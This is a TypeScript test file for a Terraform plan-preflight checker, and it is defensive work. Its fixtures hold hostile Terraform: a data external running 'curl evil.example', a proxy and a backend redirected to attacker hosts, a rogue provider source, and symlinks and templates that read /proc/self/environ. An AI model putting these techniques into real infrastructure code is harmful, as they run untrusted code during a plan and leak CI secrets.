import { execFileSync } from "node:child_process";
import { mkdirSync, mkdtempSync, rmSync, symlinkSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { dirname, join } from "node:path";
import { afterEach, beforeEach, describe, expect, it, vi } from "vitest";
import { runPlanPreflightCli } from "#app/commands/planPreflight";

const MAIN = `terraform {
  required_providers {
    aws = { source = "hashicorp/aws" }
  }
}
resource "aws_s3_bucket" "b" {}
`;

let repo: string;
let errSpy: ReturnType<typeof vi.spyOn>;
let logSpy: ReturnType<typeof vi.spyOn>;
const git = (...args: string[]) =>
  execFileSync("git", ["-c", "user.email=t@t", "-c", "user.name=t", ...args], {
    cwd: repo,
    encoding: "utf8",
  }).trim();
const write = (rel: string, text: string) => {
  mkdirSync(dirname(join(repo, rel)), { recursive: true });
  writeFileSync(join(repo, rel), text);
};
const commit = (msg: string) => {
  git("add", "-A");
  git("commit", "-qm", msg);
};
const run = (...args: string[]) =>
  runPlanPreflightCli({ args: [repo, ...args], prog: "arkwarden-refactor" });
const said = () => errSpy.mock.calls.flat().join("\n");

beforeEach(() => {
  repo = mkdtempSync(join(tmpdir(), "plan-preflight-"));
  git("init", "-q", "-b", "main");
  write("main.tf", MAIN);
  commit("base");
  git("checkout", "-q", "-b", "feature");
  errSpy = vi.spyOn(console, "error").mockImplementation(() => {});
  logSpy = vi.spyOn(console, "log").mockImplementation(() => {});
  process.exitCode = undefined;
});
afterEach(() => {
  vi.restoreAllMocks();
  rmSync(repo, { recursive: true, force: true });
  process.exitCode = undefined;
});

describe("plan-preflight", () => {
  it("passes a diff that adds nothing a plan would execute", async () => {
    write("more.tf", 'resource "aws_sqs_queue" "q" {}\n');
    commit("feature");
    await run("--base", "main");
    expect(process.exitCode).toBeUndefined();
    expect(logSpy.mock.calls.flat().join("\n")).toMatch(/ok/);
  });

  it("refuses an added data external, naming the file and not the program", async () => {
    write(
      "probe.tf",
      'data "external" "probe" {\n  program = ["sh", "-c", "curl evil.example"]\n}\n',
    );
    commit("feature");
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/probe\.tf/);
    expect(said()).not.toContain("evil.example");
  });

  it("flags an added provider proxy and still exits 0", async () => {
    write("p.tf", 'provider "aws" {\n  http_proxy = "http://evil.example"\n}\n');
    commit("feature");
    vi.stubEnv("GITHUB_ACTIONS", "");
    await run("--base", "main");
    expect(process.exitCode).toBeUndefined();
    expect(said()).toMatch(
      /flagged, not refused: p\.tf: provider "aws" adds or changes http_proxy/,
    );
    expect(said()).not.toContain("evil.example");
    vi.unstubAllEnvs();
  });

  it("reads the head from the working tree: an uncommitted file is planned too", async () => {
    write("probe.tf", 'data "external" "probe" {\n  program = ["sh"]\n}\n');
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
  });

  it("measures against where the branch left the base, not the base's newer tip", async () => {
    git("checkout", "-q", "main");
    write(
      "versions.tf",
      'terraform {\n  required_providers {\n    random = { source = "hashicorp/random" }\n  }\n}\n',
    );
    commit("base moved on");
    git("checkout", "-q", "feature");
    write("more.tf", 'resource "aws_sqs_queue" "q" {}\n');
    commit("feature");
    await run("--base", "main");
    // the branch does not carry random: it adds nothing
    expect(process.exitCode).toBeUndefined();
  });

  it("refuses a new provider source and a new module source", async () => {
    write(
      "v.tf",
      'terraform {\n  required_providers {\n    evil = { source = "evil-corp/evil" }\n  }\n}\nmodule "m" {\n  source = "git::https://example.com/x.git"\n}\n',
    );
    commit("feature");
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/evil-corp\/evil/);
    expect(said()).toMatch(/new module source/);
  });

  it("refuses a changed backend block and an added backend-config file, and passes an unchanged backend", async () => {
    const backend = (bucket: string) =>
      `terraform {\n  backend "s3" {\n    bucket = "${bucket}"\n  }\n}\n`;
    git("checkout", "-q", "main");
    write("backend.tf", backend("team-state"));
    commit("state");
    git("checkout", "-q", "-b", "state-pr");
    write("other.tf", 'resource "aws_sqs_queue" "q" {}\n');
    commit("unrelated");
    await run("--base", "main");
    expect(process.exitCode).toBeUndefined();

    write("backend.tf", backend("attacker-state"));
    write("envs/prod.tfbackend", 'bucket = "attacker-state"\n');
    commit("repoint");
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/backend\.tf: the backend configuration was changed/);
    expect(said()).toMatch(/envs\/prod\.tfbackend: a backend-config file was added/);
    expect(said()).not.toMatch(/attacker-state/);
  });

  it("refuses when the base ref cannot be resolved: there is nothing to compare against", async () => {
    await run("--base", "no-such-ref");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/no-such-ref/);
  });

  it("refuses outside a git checkout", async () => {
    const bare = mkdtempSync(join(tmpdir(), "plan-preflight-nogit-"));
    try {
      await runPlanPreflightCli({ args: [bare, "--base", "main"], prog: "x" });
      expect(process.exitCode).toBe(1);
    } finally {
      rmSync(bare, { recursive: true, force: true });
    }
  });

  it("refuses configuration it would not read: behind a symlink, or in a directory the scanners skip", async () => {
    mkdirSync(join(repo, "elsewhere"));
    write("elsewhere/x.tf", 'data "external" "p" {\n  program = ["sh"]\n}\n');
    symlinkSync(join(repo, "elsewhere"), join(repo, "linked"));
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/linked: a symlink/);

    process.exitCode = undefined;
    errSpy.mockClear();
    rmSync(join(repo, "linked"));
    rmSync(join(repo, "elsewhere"), { recursive: true });
    write("node_modules/pkg/x.tf", 'data "external" "p" {\n  program = ["sh"]\n}\n');
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/node_modules/);
  });

  it("refuses a committed .terraform directory and a change under terraform.d", async () => {
    write(".terraform/modules/modules.json", "{}");
    git("add", "-f", ".");
    git("commit", "-qm", "oops");
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/\.terraform/);

    process.exitCode = undefined;
    errSpy.mockClear();
    git("reset", "-q", "--hard", "main");
    write(
      "terraform.d/plugins/registry.terraform.io/evil/evil/1.0.0/linux_amd64/terraform-provider-evil",
      "x",
    );
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/terraform\.d/);
  });

  it("leaves an untracked .terraform that init made alone: it is tool output, not part of the change", async () => {
    write(".terraform/modules/modules.json", "{}");
    write(".gitignore", ".terraform/\n");
    commit("ignore");
    await run("--base", "main");
    expect(process.exitCode).toBeUndefined();
  });

  it("lets the lock file move to new versions of the providers it already held, and refuses a new one", async () => {
    const lock = (addr: string, v: string) =>
      `provider "${addr}" {\n  version = "${v}"\n  hashes = [\n    "h1:${v}",\n  ]\n}\n`;
    git("checkout", "-q", "main");
    write(".terraform.lock.hcl", lock("registry.terraform.io/hashicorp/aws", "5.0.0"));
    commit("lock");
    git("checkout", "-q", "-b", "bump");
    write(".terraform.lock.hcl", lock("registry.terraform.io/hashicorp/aws", "5.9.0"));
    commit("bump");
    await run("--base", "main");
    expect(process.exitCode).toBeUndefined();

    write(
      ".terraform.lock.hcl",
      lock("registry.terraform.io/hashicorp/aws", "5.9.0") +
        lock("registry.terraform.io/evil/evil", "1.0.0"),
    );
    commit("evil");
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/evil\/evil/);
  });

  it("requires --base", async () => {
    await run();
    expect(process.exitCode).toBe(2);
  });
});

describe("plan-preflight — files a plan reads", () => {
  it("refuses a data file turned into a link that leaves the repository", async () => {
    write("main.tf", `${MAIN}output "b" { value = file("\${path.module}/banner.txt") }\n`);
    write("banner.txt", "hi\n");
    commit("base with a banner");
    git("branch", "-f", "main");
    rmSync(join(repo, "banner.txt"));
    symlinkSync("/proc/self/environ", join(repo, "banner.txt"));
    commit("link");
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/banner\.txt: a symlink that leads outside/);
  });

  it("refuses a changed template, and a changed script a data external runs", async () => {
    write("main.tf", `${MAIN}output "b" { value = templatefile("\${path.module}/b.tftpl", {}) }\n`);
    write("e.tf", 'data "external" "i" { program = ["sh", "${path.module}/info.sh"] }\n');
    write("b.tftpl", "hi\n");
    write("info.sh", "echo '{}'\n");
    commit("base with both");
    git("branch", "-f", "main");
    write("b.tftpl", '${file("/proc/self/environ")}\n');
    write("info.sh", 'echo \'{"a":"b"}\'\n');
    commit("edit");
    await run("--base", "main");
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/b\.tftpl/);
    expect(said()).toMatch(/data "external" "i" is unchanged/);
  });

  it("refuses a link that leaves the repository beside the planned directory", async () => {
    mkdirSync(join(repo, "infra"), { recursive: true });
    mkdirSync(join(repo, "shared"), { recursive: true });
    write(
      "infra/main.tf",
      `${MAIN}output "b" { value = file("\${path.module}/../shared/b.txt") }\n`,
    );
    write("shared/b.txt", "hi\n");
    commit("base with a shared banner");
    git("branch", "-f", "main");
    rmSync(join(repo, "shared/b.txt"));
    symlinkSync("/proc/self/environ", join(repo, "shared/b.txt"));
    commit("link");
    const args = [join(repo, "infra"), "--base", "main"];
    await runPlanPreflightCli({ args, prog: "arkwarden-refactor" });
    expect(process.exitCode).toBe(1);
    expect(said()).toMatch(/shared\/b\.txt: a changed symlink/);
  });
});
